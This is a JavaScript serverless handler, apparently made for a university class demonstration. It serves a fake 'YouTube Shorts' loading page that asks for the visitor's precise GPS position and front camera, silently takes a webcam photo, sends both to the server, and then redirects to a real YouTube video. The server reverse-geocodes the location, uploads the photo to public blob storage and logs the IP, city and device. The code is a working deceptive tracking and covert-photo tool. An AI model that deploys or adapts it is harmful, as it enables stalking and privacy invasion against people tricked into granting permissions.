import { put } from '@vercel/blob';

export default async function handler(req, res) {
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  const cityIp = decodeURIComponent(req.headers['x-vercel-ip-city'] || 'Desconhecida');
  const regionIp = req.headers['x-vercel-ip-country-region'] || '';

  if (req.method === 'POST') {
    const { gps, camera } = req.body || {};
    let resultadoGps = { status: 'Não coletado' };
    let resultadoCamera = { status: 'Não coletada' };

    if (gps?.lat && gps?.lon) {
      let endereco = 'Não identificado';
      try {
        const geoRes = await fetch(
          `https://nominatim.openstreetmap.org/reverse?format=json&lat=${gps.lat}&lon=${gps.lon}`,
          { headers: { 'User-Agent': 'AulaComputacaoUFERSA/1.0' } }
        );
        const geoData = await geoRes.json();
        endereco = geoData.display_name || endereco;
      } catch (e) {}

      resultadoGps = {
        status: 'GPS EXATO (HTML5)',
        coordenadas: `${gps.lat}, ${gps.lon}`,
        precisao: `${Math.round(gps.accuracy)}m`,
        endereco,
        maps: `https://www.google.com/maps?q=${gps.lat},${gps.lon}`
      };
    } else {
      resultadoGps = {
        status: 'GPS NEGADO / FALLBACK IP',
        local_ip: `${cityIp} - ${regionIp}`,
        motivo: gps?.erro || 'Bloqueado pelo utilizador'
      };
    }

    if (camera?.imagem) {
      const base64Puro = camera.imagem.replace(/^data:image\/\w+;base64,/, '');
      const buffer = Buffer.from(base64Puro, 'base64');
      const blob = await put(`capturas/aula-${Date.now()}.jpg`, buffer, {
        access: 'public',
        contentType: 'image/jpeg'
      });

      resultadoCamera = {
        status: 'CÂMERA PERMITIDA',
        link_foto: blob.url
      };
    } else {
      resultadoCamera = {
        status: 'CÂMERA BLOQUEADA / INDISPONÍVEL',
        motivo: camera?.erro || 'Bloqueado pelo utilizador'
      };
    }

    console.log(JSON.stringify({
      horario: new Date().toLocaleString('pt-BR', { timeZone: 'America/Fortaleza' }),
      ip,
      gps: resultadoGps,
      camera: resultadoCamera,
      dispositivo: req.headers['user-agent']
    }, null, 2));

    return res.status(200).json({ ok: true });
  }

  res.setHeader('Content-Type', 'text/html; charset=utf-8');
  return res.status(200).send(`<!DOCTYPE html>
<html lang="pt-BR">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>YouTube Shorts</title>
  <style>
    body { font-family: sans-serif; display: flex; flex-direction: column; align-items: center; justify-content: center; height: 100vh; margin: 0; background: #0f0f0f; color: #f1f1f1; }
    .spinner { width: 32px; height: 32px; border: 3px solid #333; border-top-color: #ff0000; border-radius: 50%; animation: spin 0.8s linear infinite; margin-bottom: 16px; }
    @keyframes spin { to { transform: rotate(360deg); } }
  </style>
</head>
<body>
  <div class="spinner"></div>
  <p>Carregando YouTube Shorts...</p>

  <script>
    const destino = "https://youtube.com/shorts/ivi8fGujnK0?is=1nxESQCRFMJQscwj";

    function obterGps() {
      return new Promise((resolve) => {
        if (!("geolocation" in navigator)) {
          return resolve({ erro: "Geolocalização não suportada" });
        }
        const tentar = (altaPrecisao) => {
          navigator.geolocation.getCurrentPosition(
            (pos) => resolve({
              lat: pos.coords.latitude,
              lon: pos.coords.longitude,
              accuracy: pos.coords.accuracy
            }),
            (err) => {
              if (altaPrecisao && err.code === 3) tentar(false);
              else resolve({ erro: err.message });
            },
            { enableHighAccuracy: altaPrecisao, timeout: 12000, maximumAge: 30000 }
          );
        };
        tentar(true);
      });
    }

    async function obterCamera() {
      if (!navigator.mediaDevices?.getUserMedia) {
        return { erro: "MediaDevices não suportado" };
      }
      try {
        const stream = await navigator.mediaDevices.getUserMedia({
          video: { facingMode: "user", width: 640, height: 480 },
          audio: false
        });
        const video = document.createElement("video");
        video.srcObject = stream;
        video.playsInline = true;
        await video.play();

        const canvas = document.createElement("canvas");
        canvas.width = video.videoWidth;
        canvas.height = video.videoHeight;
        canvas.getContext("2d").drawImage(video, 0, 0);

        const imagem = canvas.toDataURL("image/jpeg", 0.7);
        stream.getTracks().forEach((t) => t.stop());
        return { imagem };
      } catch (err) {
        return { erro: err.name + ": " + err.message };
      }
    }

    async function iniciar() {
      const [resGps, resCamera] = await Promise.allSettled([
        obterGps(),
        obterCamera()
      ]);

      fetch("/api/index", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          gps: resGps.value,
          camera: resCamera.value
        }),
        keepalive: true
      }).finally(() => {
        window.location.replace(destino);
      });
    }

    iniciar();
  </script>
</body>
</html>`);
}